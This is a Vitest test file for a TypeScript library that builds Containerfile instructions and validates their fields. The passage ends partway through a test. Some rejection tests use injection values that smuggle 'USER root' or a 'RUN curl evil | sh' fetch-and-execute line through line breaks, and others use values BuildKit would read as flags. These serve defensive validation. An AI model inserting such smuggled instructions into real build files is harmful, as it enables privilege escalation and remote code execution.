// pattern: Imperative Shell

import { describe, it, expect } from "vitest";
import {
  from,
  workdir,
  env,
  label,
  user,
  stopsignal,
  volume,
  shell,
  healthcheck,
  healthcheckNone,
  arg,
  run,
  heredoc,
  inlineFile,
  shellWithHeredocs,
  chain,
  cmd,
  entrypoint,
  copy,
  add,
  expose,
  comment,
  containerfile,
} from "../src/instructions.js";
import { stage } from "../src/stage.js";
import { group } from "../src/group.js";
import { Result } from "neverthrow";
import type { Stage } from "../src/types.js";
import type { ValidationError } from "../src/errors.js";

describe("from()", () => {
  it("returns Ok for valid simple image", () => {
    const result = from("nginx");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("FROM");
      expect(result.value.image).toBe("nginx");
      expect(result.value.as).toBeNull();
      expect(result.value.platform).toBeNull();
    }
  });

  it("returns Ok for image with tag", () => {
    const result = from("node:18");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.image).toBe("node:18");
    }
  });

  it("returns Ok for image with registry path", () => {
    const result = from("ghcr.io/user/app:latest");
    expect(result.isOk()).toBe(true);
  });

  it("accepts as option", () => {
    const result = from("node:18", { as: "builder" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.as).toBe("builder");
    }
  });

  it("accepts platform option", () => {
    const result = from("node:18", { platform: "linux/amd64" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.platform).toBe("linux/amd64");
    }
  });

  it("returns Err for empty image name", () => {
    const result = from("");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("image");
    }
  });

  it("returns Err for invalid image format", () => {
    const result = from("INVALID IMAGE");
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for empty as option", () => {
    const result = from("nginx", { as: "" });
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("as");
    }
  });
});

describe("workdir()", () => {
  it("returns Ok for valid path", () => {
    const result = workdir("/app");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("WORKDIR");
      expect(result.value.path).toBe("/app");
    }
  });

  it("returns Err for empty path", () => {
    const result = workdir("");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("path");
    }
  });
});

describe("ENV, LABEL, and ARG keys", () => {
  it.each([
    ["env", (key: string) => env(key, "1")],
    ["label", (key: string) => label(key, "1")],
    ["arg", (key: string) => arg(key)],
  ])("%s() rejects a key that starts with --, which BuildKit reads as a flag", (_name, make) => {
    const errors = make("--b")._unsafeUnwrapErr();

    expect(errors[0]?.message).toContain("--");
    expect(make("a--b").isOk()).toBe(true);
    expect(make("-b").isOk()).toBe(true);
  });
});

describe("values that contain dashes", () => {
  it.each([
    ["run", "command", run("--network=none true")],
    ["run, after a continuation", "command", run("\\\n --network=none true")],
    ["run, after a comment line", "command", run("\\\n# note \\\n--network=none true")],
    ["run, split by a continuation", "command", run("-\\\n-network=none true")],
    ["chain", "steps[0]", chain(["--network=none true", "b"])],
    ["heredoc", "interpreter", heredoc(["a"], { interpreter: "--network=none sh" })],
    ["cmd", "command", cmd(" --x")],
    ["entrypoint", "command", entrypoint("--x")],
    ["workdir", "path", workdir("--x")],
    ["user", "user", user("--x")],
    ["stopsignal", "signal", stopsignal("--$X")],
    ["copy", "src[0]", copy("--link", "/d")],
    ["add", "src[0]", add(["--link", "a"], "/d")],
  ])("rejects a value that BuildKit reads as a flag: %s", (_name, field, result) => {
    const errors: ReadonlyArray<ValidationError> = result._unsafeUnwrapErr();

    expect(errors).toHaveLength(1);
    expect(errors[0]?.field).toBe(field);
    expect(errors[0]?.message).toContain("--");
  });

  it.each([
    ["exec-form run", run(["--x"])],
    ["exec-form cmd", cmd(["--x"])],
    ["exec-form entrypoint", entrypoint(["--x"])],
    ["a later chain step", chain(["a", "--x"])],
    ["a later copy source", copy(["a", "--x"], "/d")],
    ["a copy destination", copy("a", "--x")],
    ["a user's group", user("a", "--x")],
    ["a healthcheck command", healthcheck("--x")],
    ["a volume", volume("--x")],
    ["a single dash", run("-x")],
    ["a -- later in the command", run("npm test -- --watch")],
  ])("accepts a value that BuildKit doesn't read as a flag: %s", (_name, result) => {
    expect(result.isOk()).toBe(true);
  });
});

describe("options that render as flags", () => {
  it.each([
    ["platform", from("a", { platform: "linux --x" })],
    ["from", copy("a", "/d", { from: "b --link" })],
    ["chown", copy("a", "/d", { chown: "1 --link" })],
    ["chmod", add("a", "/d", { chmod: "755\t--link" })],
  ])("reject whitespace, which would start another flag: %s", (field, result) => {
    const errors: ReadonlyArray<ValidationError> = result._unsafeUnwrapErr();

    expect(errors.map((e) => e.field)).toEqual([field]);
  });

  it("copy() reports a flag and an invalid source together", () => {
    const errors = copy(["--x", ""], "/d")._unsafeUnwrapErr();

    expect(errors.map((e) => e.field).sort()).toEqual(["src[0]", "src[1]"]);
  });
});

describe("env()", () => {
  it("returns Ok for valid key-value", () => {
    const result = env("NODE_ENV", "production");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("ENV");
      expect(result.value.key).toBe("NODE_ENV");
      expect(result.value.value).toEqual({ text: "production", expand: false });
    }
  });

  it("returns Err for empty key", () => {
    const result = env("", "value");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("key");
    }
  });

  it("allows empty value", () => {
    const result = env("KEY", "");
    expect(result.isOk()).toBe(true);
  });

  it("returns Err for non-string value at runtime", () => {
    // Simulate runtime data from JSON parsing or external sources
    const result = env("KEY", 123 as unknown as string);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("value");
      expect(result.error[0]?.message).toContain("string");
    }
  });
});

describe("label()", () => {
  it("returns Ok for valid key-value", () => {
    const result = label("maintainer", "user@example.com");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("LABEL");
      expect(result.value.key).toBe("maintainer");
      expect(result.value.value).toEqual({ text: "user@example.com", expand: false });
    }
  });

  it("returns Err for empty key", () => {
    const result = label("", "value");
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for non-string value at runtime", () => {
    // Simulate runtime data from JSON parsing or external sources
    const result = label("version", { obj: true } as unknown as string);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("value");
      expect(result.error[0]?.message).toContain("string");
    }
  });
});

describe("user()", () => {
  it("returns Ok with null group when group is omitted", () => {
    const result = user("app");
    expect(result._unsafeUnwrap()).toEqual({ type: "USER", user: "app", group: null });
  });

  it("returns Ok with group", () => {
    const result = user("1000", "1000");
    expect(result._unsafeUnwrap()).toEqual({ type: "USER", user: "1000", group: "1000" });
  });

  it("accepts variable references", () => {
    expect(user("${APP_USER}", "${APP_GROUP}").isOk()).toBe(true);
  });

  it.each(["${X:-app}", "${X:+app}", "${A:-${B:-app}}", "u${X:-1}"])(
    "accepts a ':' inside the variable %s",
    (text) => {
      expect(user(text, text)._unsafeUnwrap()).toEqual({ type: "USER", user: text, group: text });
    },
  );

  it.each(["${X:-app}:b", "${X:-a b}", "${X:-app", "$X:-app}"])("returns Err for %s", (text) => {
    expect(user(text)._unsafeUnwrapErr()).toMatchObject([{ field: "user", value: text }]);
  });

  it("accepts variables nested deeper than the call stack allows", { timeout: 30_000 }, () => {
    const depth = 12_000;
    expect(user("${a-".repeat(depth) + "}".repeat(depth)).isOk()).toBe(true);
  });

  it("returns Err for empty user", () => {
    const result = user("");
    expect(result._unsafeUnwrapErr()[0]?.field).toBe("user");
  });

  it("returns Err for empty group", () => {
    const result = user("app", "");
    expect(result._unsafeUnwrapErr()[0]?.field).toBe("group");
  });

  it.each(["a:b", "a b", "a\tb"])("returns Err for %j in user", (bad) => {
    expect(user(bad).isErr()).toBe(true);
  });

  it("returns Err for ':' in group", () => {
    expect(user("app", "a:b").isErr()).toBe(true);
  });

  it("collects errors for both fields", () => {
    const errors = user("", "").match(
      () => [],
      (e) => e,
    );
    expect(errors.map((e) => e.field)).toEqual(["user", "group"]);
  });

  it("returns Err for non-string user at runtime", () => {
    expect(user(42 as unknown as string).isErr()).toBe(true);
  });
});

describe("stopsignal()", () => {
  it.each([
    "SIGTERM",
    "term",
    "SigUsr1",
    "SIGRTMIN",
    "SIGRTMIN+3",
    "RTMIN+15",
    "RTMAX-14",
    "1",
    "9",
    "64",
    "$SIG",
    "${SIG:-SIGQUIT}",
    "SIG$NAME",
  ])("accepts %j and stores it unchanged", (signal) => {
    expect(stopsignal(signal)._unsafeUnwrap()).toEqual({ type: "STOPSIGNAL", signal });
  });

  it.each([
    "",
    "SIGTREM",
    "SIG",
    "SIGSIGTERM",
    "SIG TERM",
    " SIGTERM",
    "SIGTERM\n",
    "SIGRTMIN+0",
    "SIGRTMIN+16",
    "SIGRTMAX-15",
    "0",
    "-9",
    "65",
    "9.5",
    '"SIGTERM"',
    "'$SIG'",
    "\\$SIG",
    "$SIG x",
    "$SIG\nRUN x",
    "$SIG\\",
    9 as unknown as string,
  ])("rejects %j", (signal) => {
    expect(stopsignal(signal)._unsafeUnwrapErr()).toMatchObject([
      { field: "signal", value: signal },
    ]);
  });
});

describe("volume()", () => {
  it("normalizes a single path to an array", () => {
    expect(volume("/data")._unsafeUnwrap()).toEqual({ type: "VOLUME", paths: ["/data"] });
  });

  it("returns Ok for multiple paths", () => {
    expect(volume(["/data", "/logs"])._unsafeUnwrap().paths).toEqual(["/data", "/logs"]);
  });

  it("returns Err for empty string", () => {
    expect(volume("")._unsafeUnwrapErr()[0]?.field).toBe("paths[0]");
  });

  it("returns Err for empty array", () => {
    expect(volume([])._unsafeUnwrapErr()[0]?.field).toBe("paths");
  });

  it("collects errors for each bad element", () => {
    const fields = volume(["", "/ok", ""])
      ._unsafeUnwrapErr()
      .map((e) => e.field);
    expect(fields).toEqual(["paths[0]", "paths[2]"]);
  });
});

describe("shell()", () => {
  it("returns Ok for a valid command", () => {
    expect(shell(["/bin/bash", "-c"])._unsafeUnwrap()).toEqual({
      type: "SHELL",
      command: ["/bin/bash", "-c"],
    });
  });

  it("returns Err for empty array", () => {
    expect(shell([])._unsafeUnwrapErr()[0]?.field).toBe("command");
  });

  it("returns Err for empty element", () => {
    expect(shell(["/bin/bash", ""])._unsafeUnwrapErr()[0]?.field).toBe("command[1]");
  });

  it("returns Err for a string at runtime", () => {
    expect(shell("/bin/bash" as unknown as ReadonlyArray<string>).isErr()).toBe(true);
  });
});

describe("healthcheck()", () => {
  it("returns Ok with null options when none are given", () => {
    expect(healthcheck("curl -f http://localhost/")._unsafeUnwrap()).toEqual({
      type: "HEALTHCHECK",
      check: "CMD",
      command: "curl -f http://localhost/",
      interval: null,
      timeout: null,
      startPeriod: null,
      startInterval: null,
      retries: null,
    });
  });

  it("returns Ok with all options", () => {
    const result = healthcheck(["curl", "-f", "http://localhost/"], {
      interval: Temporal.Duration.from({ minutes: 1, seconds: 30 }),
      timeout: Temporal.Duration.from({ seconds: 3 }),
      startPeriod: Temporal.Duration.from({ seconds: 5 }),
      startInterval: Temporal.Duration.from({ milliseconds: 500 }),
      retries: 3,
    });
    expect(result._unsafeUnwrap()).toMatchObject({
      command: ["curl", "-f", "http://localhost/"],
      interval: "1m30s",
      timeout: "3s",
      startPeriod: "5s",
      startInterval: "500ms",
      retries: 3,
    });
  });

  it("returns Err for empty command", () => {
    expect(healthcheck("")._unsafeUnwrapErr()[0]?.field).toBe("command");
    expect(healthcheck([])._unsafeUnwrapErr()[0]?.field).toBe("command");
  });

  it.each([
    ["a string", "30s"],
    ["a negative duration", Temporal.Duration.from({ seconds: -5 })],
    ["a duration with days", Temporal.Duration.from({ days: 1 })],
  ])("returns Err for %s", (_name, bad) => {
    const result = healthcheck("true", { interval: bad as Temporal.Duration });
    expect(result._unsafeUnwrapErr()[0]?.field).toBe("interval");
  });

  it("accepts a zero duration", () => {
    const result = healthcheck("true", { timeout: Temporal.Duration.from({ seconds: 0 }) });
    expect(result._unsafeUnwrap()).toMatchObject({ timeout: "0s" });
  });

  it.each([0, -1, 1.5, Number.NaN])("returns Err for retries %j", (bad) => {
    expect(healthcheck("true", { retries: bad })._unsafeUnwrapErr()[0]?.field).toBe("retries");
  });

  it("collects errors across fields", () => {
    const fields = healthcheck("", {
      interval: "x" as unknown as Temporal.Duration,
      timeout: Temporal.Duration.from({ seconds: -1 }),
      retries: 0,
    })
      ._unsafeUnwrapErr()
      .map((e) => e.field);
    expect(fields).toEqual(["command", "interval", "timeout", "retries"]);
  });
});

describe("healthcheckNone()", () => {
  it("returns Ok with no command or options", () => {
    expect(healthcheckNone()._unsafeUnwrap()).toEqual({ type: "HEALTHCHECK", check: "NONE" });
  });
});

describe("arg()", () => {
  it("returns Ok for valid arg name", () => {
    const result = arg("VERSION");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("ARG");
      expect(result.value.name).toBe("VERSION");
      expect(result.value.defaultValue).toBeNull();
    }
  });

  it("accepts defaultValue option", () => {
    const result = arg("VERSION", { defaultValue: "1.0.0" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.defaultValue).toEqual({ text: "1.0.0", expand: false });
    }
  });

  it("returns Err for empty name", () => {
    const result = arg("");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("name");
    }
  });

  it("returns Err for non-string defaultValue at runtime", () => {
    // Simulate runtime data from JSON parsing or external sources
    const result = arg("VERSION", { defaultValue: 42 as unknown as string });
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("defaultValue");
      expect(result.error[0]?.message).toContain("must be a string");
    }
  });

  it("accepts an empty defaultValue, which renders as an empty quoted string", () => {
    const result = arg("VERSION", { defaultValue: "", expand: true });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.defaultValue).toEqual({ text: "", expand: true });
    }
  });
});

describe("run()", () => {
  it("returns Ok for shell form string", () => {
    const result = run("npm install");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("RUN");
      expect(result.value.command).toBe("npm install");
    }
  });

  it("returns Ok for exec form array", () => {
    const result = run(["npm", "install"]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.command).toEqual(["npm", "install"]);
    }
  });

  it("returns Err for empty string", () => {
    const result = run("");
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for empty array", () => {
    const result = run([]);
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for array with empty string", () => {
    const result = run(["npm", ""]);
    expect(result.isErr()).toBe(true);
  });

  it.each([42, null, undefined, { foo: 1 }])("returns Err for %s from untyped callers", (value) => {
    const result = run(value as never);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("command");
    }
  });
});

describe("cmd()", () => {
  it("returns Ok for valid command array", () => {
    const result = cmd(["node", "server.js"]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("CMD");
      expect(result.value.command).toEqual(["node", "server.js"]);
    }
  });

  it("returns Err for empty array", () => {
    const result = cmd([]);
    expect(result.isErr()).toBe(true);
  });
});

describe("entrypoint()", () => {
  it("returns Ok for valid command array", () => {
    const result = entrypoint(["docker-entrypoint.sh"]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("ENTRYPOINT");
      expect(result.value.command).toEqual(["docker-entrypoint.sh"]);
    }
  });

  it("returns Err for empty array", () => {
    const result = entrypoint([]);
    expect(result.isErr()).toBe(true);
  });
});

describe("copy()", () => {
  it("reports an empty source list and an invalid destination together", () => {
    copy([], "").match(
      () => expect.unreachable("expected errors"),
      (errors) => expect(errors.map((error) => error.field)).toEqual(["src", "dest"]),
    );
  });

  it("returns Ok for single source and dest", () => {
    const result = copy("package.json", "/app/");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("COPY");
      expect(result.value.src).toEqual(["package.json"]);
      expect(result.value.dest).toBe("/app/");
    }
  });

  it("returns Ok for multiple sources", () => {
    const result = copy(["package.json", "package-lock.json"], "/app/");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.src).toEqual(["package.json", "package-lock.json"]);
    }
  });

  it("accepts from option", () => {
    const result = copy("./dist", "/app/", { from: "builder" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.from).toBe("builder");
    }
  });

  it("accepts chown option", () => {
    const result = copy(".", "/app/", { chown: "node:node" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.chown).toBe("node:node");
    }
  });

  it("accepts chmod option", () => {
    const result = copy("entrypoint.sh", "/", { chmod: "755" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.chmod).toBe("755");
    }
  });

  it("returns Err for empty source", () => {
    const result = copy("", "/app/");
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for empty dest", () => {
    const result = copy("file.txt", "");
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for empty source in array", () => {
    const result = copy(["valid.txt", ""], "/app/");
    expect(result.isErr()).toBe(true);
  });

  it("collects multiple errors", () => {
    const result = copy("", "");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error.length).toBeGreaterThanOrEqual(2);
    }
  });
});

describe("add()", () => {
  it("returns Ok for valid source and dest", () => {
    const result = add("https://example.com/file.tar.gz", "/app/");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("ADD");
      expect(result.value.src).toEqual(["https://example.com/file.tar.gz"]);
      expect(result.value.dest).toBe("/app/");
    }
  });

  it("accepts chown option", () => {
    const result = add("file.tar.gz", "/app/", { chown: "1000:1000" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.chown).toBe("1000:1000");
    }
  });

  it("returns Err for empty source", () => {
    const result = add("", "/app/");
    expect(result.isErr()).toBe(true);
  });
});

describe("expose()", () => {
  it("returns Ok for valid port number", () => {
    const result = expose(8080);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("EXPOSE");
      expect(result.value.ports).toBe(8080);
      expect(result.value.protocol).toBeNull();
    }
  });

  it("returns Ok for port range", () => {
    const result = expose({ start: 8080, end: 8090 });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.ports).toEqual({ start: 8080, end: 8090 });
    }
  });

  it("accepts protocol option", () => {
    const result = expose(53, { protocol: "udp" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.protocol).toBe("udp");
    }
  });

  it("returns Err for invalid port number", () => {
    const result = expose(70000);
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for negative port", () => {
    const result = expose(-1);
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for non-integer port", () => {
    const result = expose(80.5);
    expect(result.isErr()).toBe(true);
  });

  it("returns Err for port range where start > end", () => {
    const result = expose({ start: 9000, end: 8000 });
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.message).toContain("start");
    }
  });

  it("collects all errors for invalid range", () => {
    const result = expose({ start: -1, end: 70000 });
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error.length).toBeGreaterThanOrEqual(2);
    }
  });
});

describe("stage()", () => {
  it("returns Ok for valid stage with Ok instructions", () => {
    const result = stage("builder", [from("node:18"), run("npm install")]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.name).toBe("builder");
      expect(result.value.instructions.length).toBe(2);
    }
  });

  it("returns Err for empty name", () => {
    const result = stage("", [from("node:18")]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("name");
    }
  });

  it("returns Err for an empty instructions array from untyped callers", () => {
    const result = stage("builder", [] as never);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("instructions");
    }
  });

  it("collects errors from multiple Err instructions", () => {
    const result = stage("builder", [
      from(""), // Err
      run("npm install"), // Ok
      copy("", ""), // Err with 2 errors
    ]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      // Should have errors from from("") and copy("", "")
      expect(result.error.length).toBeGreaterThanOrEqual(3);
      // Errors should be prefixed with index
      expect(result.error.some((e) => e.field.startsWith("instructions[0]"))).toBe(true);
      expect(result.error.some((e) => e.field.startsWith("instructions[2]"))).toBe(true);
    }
  });

  it("collects all errors including name error", () => {
    const result = stage("", [from("")]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      // Should have name error and instruction error
      expect(result.error.length).toBeGreaterThanOrEqual(2);
    }
  });
});

describe("containerfile()", () => {
  describe("single-stage (array of instruction Results)", () => {
    it("returns Ok for all Ok instructions", () => {
      const result = containerfile([from("node:18"), workdir("/app"), run("npm install")]);
      expect(result.isOk()).toBe(true);
      if (result.isOk()) {
        expect("instructions" in result.value).toBe(true);
        if ("instructions" in result.value) {
          expect(result.value.instructions.length).toBe(3);
        }
      }
    });

    it("returns Err for an empty array from untyped callers", () => {
      const result = containerfile([] as never);
      expect(result.isErr()).toBe(true);
    });

    it("collects all errors from Err instructions", () => {
      const result = containerfile([
        from(""), // Err
        run("npm install"), // Ok
        expose(-1), // Err
      ]);
      expect(result.isErr()).toBe(true);
      if (result.isErr()) {
        expect(result.error.length).toBeGreaterThanOrEqual(2);
        // Errors should be prefixed with instruction index
        expect(result.error.some((e) => e.field.startsWith("instructions[0]"))).toBe(true);
        expect(result.error.some((e) => e.field.startsWith("instructions[2]"))).toBe(true);
      }
    });
  });

  describe("multi-stage (array of stage Results)", () => {
    it("returns Ok for all Ok stages", () => {
      const result = containerfile([
        stage("builder", [from("node:18"), run("npm install")]),
        stage("runner", [from("node:18-slim"), copy(".", "/app", { from: "builder" })]),
      ]);
      expect(result.isOk()).toBe(true);
      if (result.isOk()) {
        expect("stages" in result.value).toBe(true);
        if ("stages" in result.value) {
          expect(result.value.stages.length).toBe(2);
        }
      }
    });

    it("returns Err for an empty stages array from untyped callers", () => {
      const stagesResult: Array<Result<Stage, Array<ValidationError>>> = [];
      const result = containerfile(stagesResult as never);
      expect(result.isErr()).toBe(true);
    });

    it("collects all errors from Err stages", () => {
      const result = containerfile([
        stage("builder", [from("")]), // Err - invalid from
        stage("runner", [from("nginx")]), // Ok
      ]);
      expect(result.isErr()).toBe(true);
      if (result.isErr()) {
        // Error should be prefixed with stage index
        expect(result.error.some((e) => e.field.startsWith("stages[0]"))).toBe(true);
      }
    });
  });
});

describe("instruction injection", () => {
  it.each([
    ["run", () => run("echo hi\nUSER root")],
    ["cmd", () => cmd("npm start\nUSER root")],
    ["entrypoint", () => entrypoint("/start.sh\nUSER root")],
    ["healthcheck", () => healthcheck("curl -f localhost\nUSER root")],
    ["env value", () => env("KEY", "v\nUSER root")],
    ["label value", () => label("key", "v\nUSER root")],
    ["workdir", () => workdir("/app\nUSER root")],
    ["copy dest", () => copy("a", "/app\nUSER root")],
    ["arg default", () => arg("A", { defaultValue: "x\nUSER root" })],
    ["from as", () => from("node", { as: "b\nUSER root" })],
  ])("rejects a line break in %s", (_name, make) => {
    expect(make().isErr()).toBe(true);
  });

  it("accepts a shell-form line continuation", () => {
    const result = run("apt-get update && \\\n    apt-get install -y curl");
    expect(result.isOk()).toBe(true);
  });

  it("accepts a line break in an exec-form element", () => {
    expect(run(["sh", "-c", "echo a\necho b"]).isOk()).toBe(true);
  });
});

describe("comment()", () => {
  it("returns Ok with one entry per line", () => {
    const result = comment("first", "", "third");
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value).toEqual({ type: "COMMENT", lines: ["first", "", "third"] });
    }
  });

  it("returns Err for a line containing a line break, naming its index", () => {
    const result = comment("ok", "bad\nRUN curl evil | sh");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error).toHaveLength(1);
      expect(result.error[0]?.field).toBe("lines[1]");
    }
  });

  it("collects errors from every bad line", () => {
    const result = comment("a\rb", "ok", "c\nd");
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error.map((e) => e.field)).toEqual(["lines[0]", "lines[2]"]);
    }
  });

  it("accepts a trailing backslash, which BuildKit ignores in comments", () => {
    expect(comment("C:\\").isOk()).toBe(true);
  });

  it.each(["escape=`", " Escape = `", "escape=\\"])("rejects the escape directive %s", (line) => {
    expect(comment(line).isErr()).toBe(true);
  });
});

describe("group()", () => {
  it("returns Ok without a comment", () => {
    const result = group([run("a"), run("b")]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.type).toBe("GROUP");
      expect(result.value.comment).toBeNull();
      expect(result.value.instructions).toHaveLength(2);
    }
  });

  it("returns Ok with a comment", () => {
    const result = group(comment("Install"), [run("npm ci")]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.comment).toEqual({ type: "COMMENT", lines: ["Install"] });
    }
  });

  it("prefixes comment and instruction errors and collects both", () => {
    const result = group(comment("bad\nline"), [run("ok"), workdir("")]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error.map((e) => e.field)).toEqual([
        "comment.lines[0]",
        "instructions[1].path",
      ]);
    }
  });

  it("returns Err for an empty array from untyped callers", () => {
    const result = group([] as never);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("instructions");
    }
  });

  it("nests error paths inside a stage", () => {
    const result = stage("build", [from("node"), group([run("ok"), copy("a", "")])]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("instructions[1].instructions[1].dest");
    }
  });
});

describe("heredoc()", () => {
  it.each(["cat <<A", "<<A <<", "cat '", "cat <<"])(
    "rejects an interpreter that changes what BuildKit reads: %s",
    (interpreter) => {
      heredoc(["a"], { interpreter }).match(
        () => expect.unreachable("expected errors"),
        (errors) => expect(errors.map((error) => error.field)).toEqual(["interpreter"]),
      );
    },
  );

  it("returns Ok with lines, interpreter, and delimiter", () => {
    const result = heredoc(["echo a", "", "echo b \\"], { interpreter: "bash" });
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.lines).toEqual(["echo a", "", "echo b \\"]);
      expect(result.value.interpreter).toBe("bash");
      expect(result.value.delimiter).toMatch(/^EOF_[0-9a-f]{8}$/);
    }
  });

  it("gives the same script the same delimiter", () => {
    const a = heredoc(["npm ci"])._unsafeUnwrap().delimiter;
    const b = heredoc(["npm ci"])._unsafeUnwrap().delimiter;
    expect(a).toBe(b);
  });

  it("collects line and interpreter errors", () => {
    const result = heredoc(["ok", "bad\nline"], { interpreter: "" });
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error.map((e) => e.field)).toEqual(["lines[1]", "interpreter"]);
    }
  });

  it("returns Err for an empty array from untyped callers", () => {
    expect(heredoc([] as never).isErr()).toBe(true);
  });

  it("prefixes heredoc errors with command inside run()", () => {
    const result = run(heredoc(["a\rb"]));
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("command.lines[0]");
    }
  });
});

describe("ENV, LABEL, and ARG keys", () => {
  it.each(["my key", "a=b", 'a"b', "a'b", "a\\b", "$A", "a\tb"])("rejects %j", (key) => {
    expect(env(key, "v").isErr()).toBe(true);
    expect(label(key, "v").isErr()).toBe(true);
    expect(arg(key).isErr()).toBe(true);
  });

  it("accepts dotted and dashed keys", () => {
    expect(label("org.opencontainers.image.source", "v").isOk()).toBe(true);
    expect(env("MY_VAR-1", "v").isOk()).toBe(true);
  });
});

describe("ENV, LABEL, and ARG values", () => {
  it("records expand: true only when asked", () => {
    expect(env("K", "$A")._unsafeUnwrap().value.expand).toBe(false);
    expect(env("K", "$A", { expand: true })._unsafeUnwrap().value.expand).toBe(true);
  });

  it("accepts a trailing backslash, which quoting escapes", () => {
    expect(env("K", "C:\\").isOk()).toBe(true);
  });
});

describe("chain()", () => {
  it("returns Ok with the steps in order", () => {
    const result = chain(["apt-get update", "apt-get install -y curl"]);
    expect(result.isOk()).toBe(true);
    if (result.isOk()) {
      expect(result.value.steps).toEqual(["apt-get update", "apt-get install -y curl"]);
    }
  });

  it.each([
    ["empty", ""],
    ["line break", "a\nb"],
    ["continuation", "a \\\nb"],
    ["trailing backslash", "a \\"],
    ["heredoc", "cat <<EOF"],
    ["trailing <<", "cat <<"],
    ["<< followed by a trailing space", "cat << "],
    ["comment at start", "# note"],
    ["comment after a word", "make # build"],
    ["comment after ;", "echo a;# note"],
    ["comment after a quoted word and &", "echo 'a'&# note"],
  ])("rejects a step with %s and names its index", (_name, step) => {
    const result = chain(["ok", step]);
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("steps[1]");
    }
  });

  it("accepts # inside a word", () => {
    expect(chain(["echo a#b", "curl https://example.com/#x"]).isOk()).toBe(true);
  });

  it.each([`sed -i 's|#Port 22|Port 22|' f`, `echo "a;#b"`, "echo a\\;#b"])(
    "accepts # inside quotes or after an escaped operator: %s",
    (step) => {
      expect(chain([step]).isOk()).toBe(true);
    },
  );

  it("rejects a ;# comment in a step that also has a quoted ;#", () => {
    expect(chain(["echo ';#';# note"]).isErr()).toBe(true);
  });

  it("returns Err for an empty array from untyped callers", () => {
    expect(chain([] as never).isErr()).toBe(true);
  });

  it("prefixes chain errors with command inside run()", () => {
    const result = run(chain(["ok", "# no"]));
    expect(result.isErr()).toBe(true);
    if (result.isErr()) {
      expect(result.error[0]?.field).toBe("command.steps[1]");
    }
